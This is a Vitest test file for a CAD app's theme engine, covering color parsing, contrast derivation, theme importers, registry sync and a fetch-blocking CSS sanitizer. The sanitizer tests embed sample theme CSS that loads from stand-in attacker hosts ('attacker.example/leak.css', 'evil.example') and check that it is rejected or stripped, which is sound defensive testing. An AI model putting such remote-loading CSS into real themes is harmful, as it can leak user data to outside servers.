// @vitest-environment happy-dom
// Stage T1 tests: unified multi-theme engine, OKLCH color parsing & contrast derivation, T3 Code v1 JSON and VS Code
// JSONC theme importers, fetch-blocking CSS sanitizer, two-tier CAD token bridge, cross-tab sync, and host themes.

import { act, createElement } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, describe, expect, it } from "vitest";
import { resolvedThemeId } from "../src/ui/mount.js";
import { configurePrefsStorage, setPref, usePrefs, type PrefsStorage } from "../src/ui/prefs.js";
import { useStore } from "../src/ui/store.js";
import { activeCadTokens, applyTheme, FIXED, resolveCadTokens, THEMES, uiThemeCssVariables } from "../src/ui/theme.js";
import { selectTheme, useCadTokens } from "../src/ui/theme/hooks.js";
import {
  createVividThemeColors,
  parseThemeColor,
  parseThemeRgbColor,
  themeColorToHex,
  themeColorToOpaqueHex,
  themeContrastRatio,
  themeRelativeLuminance,
} from "../src/ui/theme/colors.js";
import {
  applyThemeCss,
  detachThemeCss,
  readAppliedThemeCss,
  themeCssLoadsRemoteFiles,
  themeCssValueFetches,
} from "../src/ui/theme/cssSanitizer.js";
import {
  importThemeJson,
  isThemeId,
  parseThemeFile,
  parseVsCodeThemeFile,
  serializeThemeFile,
  stripJsonc,
} from "../src/ui/theme/importers.js";
import { BUILT_IN_THEMES, DEFAULT_THEME_ID, getThemeColorsForMode } from "../src/ui/theme/palettes.js";
import {
  configureThemes,
  findTheme,
  installCustomTheme,
  listThemes,
  removeCustomTheme,
  resolveActiveTheme,
  THEMES_STORAGE_KEY,
} from "../src/ui/theme/registry.js";
import { THEME_CSS_MAX_LENGTH } from "../src/ui/theme/types.js";

function memoryStorage(): PrefsStorage & {
  readonly data: Map<string, string>;
  notify(key: string, value: string | null): void;
} {
  const data = new Map<string, string>();
  const listeners = new Map<string, Set<(v: string | null) => void>>();
  return {
    data,
    getItem: (k) => data.get(k) ?? null,
    setItem: (k, v) => void data.set(k, v),
    subscribe: (k, fn) => {
      let set = listeners.get(k);
      if (!set) listeners.set(k, (set = new Set()));
      set.add(fn);
      return () => set.delete(fn);
    },
    notify: (k, v) => {
      if (v === null) data.delete(k);
      else data.set(k, v);
      for (const fn of listeners.get(k) ?? []) fn(v);
    },
  };
}

describe("color parsing and OKLCH derivation", () => {
  it("parses hex, rgb, hsl, and oklch literals and converts to opaque 6-digit hex for Three.js/color inputs", () => {
    expect(themeColorToHex("#3b82f6")).toBe("#3b82f6");
    expect(themeColorToHex("#fff")).toBe("#ffffff");
    expect(themeColorToHex("rgb(20, 22, 27)")).toBe("#14161b");
    expect(themeColorToHex("hsl(220 90% 56%)")).toMatch(/^#[0-9a-f]{6}$/);
    const oklch = parseThemeColor("oklch(0.62 0.18 250 / 0.5)");
    expect(oklch?.alpha).toBeCloseTo(0.5, 4);
    expect(parseThemeColor("not-a-color")).toBeNull();

    expect(themeColorToOpaqueHex("oklch(0.62 0.18 250 / 0.5)", { r: 20, g: 22, b: 27 })).toMatch(/^#[0-9a-f]{6}$/);
    expect(themeColorToOpaqueHex("#3b82f680", { r: 0, g: 0, b: 0 })).toMatch(/^#[0-9a-f]{6}$/);
  });

  it("derives readable foregrounds with >= 4.5:1 WCAG contrast and keeps mutedForeground genuinely muted", () => {
    const dark = createVividThemeColors("dark", "#141f2d", "#38bdf8");
    const light = createVividThemeColors("light", "#f4f8fc", "#0369a1");
    const darkCanvas = parseThemeRgbColor(dark.canvas, { r: 0, g: 0, b: 0 });
    const darkText = parseThemeRgbColor(dark.text, { r: 255, g: 255, b: 255 });
    const darkMuted = parseThemeRgbColor(dark.muted, { r: 0, g: 0, b: 0 });
    const darkMutedFg = parseThemeRgbColor(dark.mutedForeground, { r: 255, g: 255, b: 255 });
    expect(themeContrastRatio(darkText, darkCanvas)).toBeGreaterThanOrEqual(7);
    expect(themeContrastRatio(darkMutedFg, darkMuted)).toBeGreaterThanOrEqual(4.5);
    expect(themeContrastRatio(darkMutedFg, darkCanvas)).toBeGreaterThanOrEqual(4.5);
    expect(dark.mutedForeground).not.toBe(dark.text);
    expect(themeRelativeLuminance(darkMutedFg)).toBeLessThan(themeRelativeLuminance(darkText));

    const lightCanvas = parseThemeRgbColor(light.canvas, { r: 255, g: 255, b: 255 });
    const lightText = parseThemeRgbColor(light.text, { r: 0, g: 0, b: 0 });
    const lightMuted = parseThemeRgbColor(light.muted, { r: 255, g: 255, b: 255 });
    const lightMutedFg = parseThemeRgbColor(light.mutedForeground, { r: 0, g: 0, b: 0 });
    expect(themeContrastRatio(lightText, lightCanvas)).toBeGreaterThanOrEqual(7);
    expect(themeContrastRatio(lightMutedFg, lightMuted)).toBeGreaterThanOrEqual(4.5);
    expect(light.mutedForeground).not.toBe(light.text);
    expect(themeRelativeLuminance(lightMutedFg)).toBeGreaterThan(themeRelativeLuminance(lightText));
  });

  it("computes high-contrast --destructive-foreground independent of accent luminance", () => {
    // Bright yellow accent has dark accentForeground, while deep red error (#dc2626) needs light destructive-foreground.
    const colors = createVividThemeColors("light", "#fcfcfc", "#facc15");
    const vars = Object.fromEntries(uiThemeCssVariables(colors));
    const errRgb = parseThemeRgbColor(colors.error, { r: 220, g: 38, b: 38 });
    const destFgRgb = parseThemeRgbColor(vars["--destructive-foreground"]!, { r: 255, g: 255, b: 255 });
    expect(themeContrastRatio(destFgRgb, errRgb)).toBeGreaterThanOrEqual(4.5);
    expect(vars["--destructive-foreground"]).not.toBe(vars["--primary-foreground"]);
  });
});

describe("built-in themes, registry, host IDs, and cross-tab sync", () => {
  afterEach(() => {
    detachThemeCss();
  });

  it("ships six re-branded built-in themes, each supporting both dark and light modes", () => {
    expect(BUILT_IN_THEMES.map((t) => t.id)).toEqual(["nuocad", "neutral", "grove", "ocean", "ember", "iris"]);
    for (const t of BUILT_IN_THEMES) {
      expect(t.label.toLowerCase()).not.toContain("t3");
      expect(getThemeColorsForMode(t, "dark")).not.toBeNull();
      expect(getThemeColorsForMode(t, "light")).not.toBeNull();
    }
  });

  it("accepts non-slug host theme IDs (dots, underscores, uppercase) and persists/syncs custom themes across tabs", () => {
    expect(isThemeId("com.wingwright.studio")).toBe(true);
    expect(isThemeId("wingwright_Dark")).toBe(true);
    expect(isThemeId("bad id with spaces")).toBe(false);

    const store = memoryStorage();
    const hostTheme = {
      id: "com.wingwright.studio",
      label: "Wingwright Studio",
      appearance: "dark" as const,
      colors: createVividThemeColors("dark", "#101820", "#f59e0b"),
      cad: { viewport_top: "#0e151d", viewport_bottom: "#192430" },
    };
    const stop = configureThemes({ storage: store, hostThemes: [hostTheme] });
    try {
      expect(findTheme("com.wingwright.studio")?.source).toBe("host");
      const custom = installCustomTheme({
        id: "blueprint",
        label: "Blueprint",
        appearance: "dark",
        colors: createVividThemeColors("dark", "#0c1e38", "#60a5fa"),
      });
      expect(findTheme(custom.id)?.source).toBe("custom");
      expect(store.data.has(THEMES_STORAGE_KEY)).toBe(true);
      expect(listThemes().some((t) => t.id === "blueprint")).toBe(true);

      // Simulate another tab writing a new custom theme to nuocad.themes.
      const otherTabTheme = serializeThemeFile({
        id: "solar-cad",
        label: "Solar CAD",
        appearance: "light",
        colors: createVividThemeColors("light", "#fdf6e3", "#268bd2"),
        source: "custom",
      });
      store.notify(THEMES_STORAGE_KEY, JSON.stringify([otherTabTheme]));
      expect(findTheme("solar-cad")?.label).toBe("Solar CAD");
      expect(findTheme("blueprint")).toBeNull();

      expect(removeCustomTheme("solar-cad")).toBe(true);
      expect(findTheme("solar-cad")).toBeNull();
    } finally {
      stop();
    }
    expect(findTheme("com.wingwright.studio")).toBeNull();
  });

  it("falls back to default NuoCAD theme when an unknown themeId is requested and supports system-mode light/dark pairs", () => {
    const resolved = resolveActiveTheme("nonexistent-theme", "dark");
    expect(resolved.theme.id).toBe(DEFAULT_THEME_ID);
    expect(resolved.appearance).toBe("dark");

    const prefs = { theme: "system" as const, theme_id: "nuocad", theme_id_light: "grove", theme_id_dark: "ocean" };
    expect(resolvedThemeId(prefs, "light")).toBe("grove");
    expect(resolvedThemeId(prefs, "dark")).toBe("ocean");
    expect(resolvedThemeId({ ...prefs, theme: "dark" }, "dark")).toBe("nuocad");
  });
});

describe("T3 Code v1 JSON, VS Code JSONC importers, and CSS sanitizer", () => {
  afterEach(() => {
    detachThemeCss();
  });

  it("round-trips T3 Code v1 theme JSON and normalizes oklch/alpha CAD overrides to 6-digit hex", () => {
    const input = {
      version: 1,
      id: "midnight-cad",
      name: "Midnight CAD",
      appearance: "dark",
      colors: { canvas: "#0d1117", accent: "#58a6ff" },
      cad: { viewport_top: "oklch(0.2 0.02 250)", sketch: "#79c0ffcc" },
    };
    const res = importThemeJson(JSON.stringify(input));
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.theme.id).toBe("midnight-cad");
    expect(res.theme.cad?.viewport_top).toMatch(/^#[0-9a-f]{6}$/);
    expect(res.theme.cad?.sketch).toMatch(/^#[0-9a-f]{6}$/);

    const serialized = serializeThemeFile(res.theme);
    const reimported = parseThemeFile(serialized);
    expect(reimported.ok).toBe(true);
    if (reimported.ok) expect(reimported.theme.label).toBe("Midnight CAD");
  });

  it("strips JSONC comments and trailing commas without corrupting ',}' or ',]' inside string literals", () => {
    const jsonc = `{
      // comment with ,}
      "name": "Keep ,} and ,] intact",
      /* block comment */
      "arr": ["a,]", "b,}",],
    }`;
    const parsed = JSON.parse(stripJsonc(jsonc)) as { name: string; arr: string[] };
    expect(parsed.name).toBe("Keep ,} and ,] intact");
    expect(parsed.arr).toEqual(["a,]", "b,}"]);
  });

  it("rejects remote fetches in theme CSS, sanitizes adopted stylesheets, and enforces THEME_CSS_MAX_LENGTH", () => {
    const bad = parseThemeFile({
      version: 1,
      id: "evil",
      name: "Evil",
      appearance: "dark",
      colors: { canvas: "#111111", accent: "#3b82f6" },
      css: `@import url("https://attacker.example/leak.css");`,
    });
    expect(bad.ok).toBe(false);
    expect(themeCssLoadsRemoteFiles(`body { background: url("https://example.com/a.png"); }`)).toBe(true);
    expect(themeCssLoadsRemoteFiles(`body { background: url("data:image/svg+xml,<svg/>"); }`)).toBe(false);
    expect(themeCssValueFetches(`image-set("a.png" 1x)`)).toBe(true);

    applyThemeCss(`.nuocad-root { --radius: 0.25rem; background-image: url("https://evil.example/x.png"); }`);
    const applied = readAppliedThemeCss();
    expect(applied).toContain("--radius");
    expect(applied).not.toContain("evil.example");

    // Oversized CSS passed directly via host theme is refused.
    applyThemeCss(`.nuocad-root { --radius: 0.5rem; } /* ${"x".repeat(THEME_CSS_MAX_LENGTH)} */`);
    expect(readAppliedThemeCss()).toBe("");
  });

  it("imports VS Code JSONC color themes, maps muted foreground, rejects transparent canvas, and enforces sidebar contrast", () => {
    const vscodeJsonc = `{
      // Popular Tokyo Night style snippet
      "name": "Tokyo Night CAD",
      "type": "dark",
      "colors": {
        "editor.background": "#1a1b26",
        "editor.foreground": "#c0caf5",
        "descriptionForeground": "#7982a9",
        "sideBar.background": "#16161e",
        "sideBar.foreground": "#1d1d26",
        "button.background": "#7aa2f7",
        "button.foreground": "#15161e",
        "focusBorder": "#7aa2f7",
      },
    }`;
    const res = importThemeJson(vscodeJsonc);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.theme.id).toBe("tokyo-night-cad");
    expect(res.theme.appearance).toBe("dark");
    expect(themeColorToHex(res.theme.colors.canvas)).toBe("#1a1b26");
    expect(themeColorToHex(res.theme.colors.sidebar)).toBe("#16161e");
    expect(themeColorToHex(res.theme.colors.accent)).toBe("#7aa2f7");
    // Sidebar foreground was intentionally low-contrast (#1d1d26 on #16161e) and must be lifted >= 4.5:1.
    const sbFg = parseThemeRgbColor(res.theme.colors.sidebarForeground, { r: 255, g: 255, b: 255 });
    const sbBg = parseThemeRgbColor(res.theme.colors.sidebar, { r: 0, g: 0, b: 0 });
    expect(themeContrastRatio(sbFg, sbBg)).toBeGreaterThanOrEqual(4.5);

    // Fully transparent editor.background without opaque fallback is rejected.
    const transparent = parseVsCodeThemeFile({
      name: "Broken",
      colors: { "editor.background": "#00000000" },
    });
    expect(transparent.ok).toBe(false);
  });

  it("infers light appearance when a VS Code theme omits `type`", () => {
    const res = parseVsCodeThemeFile({
      name: "Paper",
      colors: { "editor.background": "#fafaf9", "editor.foreground": "#1c1917" },
    });
    expect(res.ok).toBe(true);
    if (res.ok) expect(res.theme.appearance).toBe("light");
  });
});

describe("two-tier CAD token bridge and DOM application", () => {
  afterEach(() => {
    detachThemeCss();
    applyTheme("dark", DEFAULT_THEME_ID);
  });

  it("harmonizes UI chrome and viewport gradient while converting CAD overrides to 6-digit hex and preserving FIXED contrast", () => {
    const colors = createVividThemeColors("dark", "#0d1b2a", "#f97316");
    const harmonized = resolveCadTokens("dark", colors, { sketch: "oklch(0.75 0.14 230 / 0.8)" });
    expect(harmonized.accent).toBe("#f97316");
    expect(harmonized.sketch).toMatch(/^#[0-9a-f]{6}$/);
    expect(harmonized.viewport_top).not.toBe(THEMES.dark.viewport_top);
    expect(FIXED.sel_edge).toBe(THEMES.light.sel_edge);
    expect(FIXED.axis_x).toBe(THEMES.light.axis_x);
  });

  it("writes namespaced --app-theme-* and CAD variables to documentElement without clobbering a host's --background", () => {
    document.documentElement.style.setProperty("--background", "#123456");
    try {
      const resolved = applyTheme("dark", "ocean");
      expect(resolved.theme.id).toBe("ocean");
      expect(document.documentElement.dataset["theme"]).toBe("dark");
      expect(document.documentElement.dataset["themeId"]).toBe("ocean");
      expect(document.documentElement.classList.contains("dark")).toBe(true);
      expect(document.documentElement.style.getPropertyValue("--app-theme-canvas")).not.toBe("");
      expect(document.documentElement.style.getPropertyValue("--app-theme-sidebar")).not.toBe("");
      expect(document.documentElement.style.getPropertyValue("--viewport_top")).not.toBe("");
      // Host's own generic --background on documentElement is untouched (Decision 5).
      expect(document.documentElement.style.getPropertyValue("--background").trim()).toBe("#123456");
      expect(activeCadTokens("dark", "ocean").accent).toBe(themeColorToHex(resolved.colors.accent));
    } finally {
      document.documentElement.style.removeProperty("--background");
    }
  });

  it("auto-switches appearance in selectTheme for single-mode themes and updates useCadTokens reactively", () => {
    (globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;
    const stopPrefs = configurePrefsStorage({ storage: null });
    const stopThemes = configureThemes({ storage: null });
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    try {
      setPref("theme", "dark");
      const lightOnly = installCustomTheme({
        id: "paper-only",
        label: "Paper Only",
        appearance: "light",
        colors: createVividThemeColors("light", "#fafaf9", "#2563eb"),
      });
      // Selecting a light-only theme while in explicit dark mode switches appearance to light automatically.
      selectTheme(lightOnly);
      expect(usePrefs.getState().prefs.theme_id).toBe("paper-only");
      expect(usePrefs.getState().prefs.theme).toBe("light");

      // In system mode, selectTheme preserves system mode instead of overriding it.
      setPref("theme", "system");
      selectTheme(lightOnly);
      expect(usePrefs.getState().prefs.theme).toBe("system");

      // useCadTokens reacts to store themeId changes.
      let seenAccent = "";
      function Probe() {
        const tokens = useCadTokens();
        seenAccent = tokens.accent;
        return createElement("span", null, tokens.accent);
      }
      act(() => root.render(createElement(Probe)));
      const before = seenAccent;
      act(() => useStore.setState({ theme: "dark", themeId: "ember" }));
      expect(seenAccent).toBe(activeCadTokens("dark", "ember").accent);
      expect(seenAccent).not.toBe(before);
    } finally {
      act(() => root.unmount());
      host.remove();
      useStore.setState({ theme: "dark", themeId: DEFAULT_THEME_ID });
      stopThemes();
      stopPrefs();
    }
  });
});
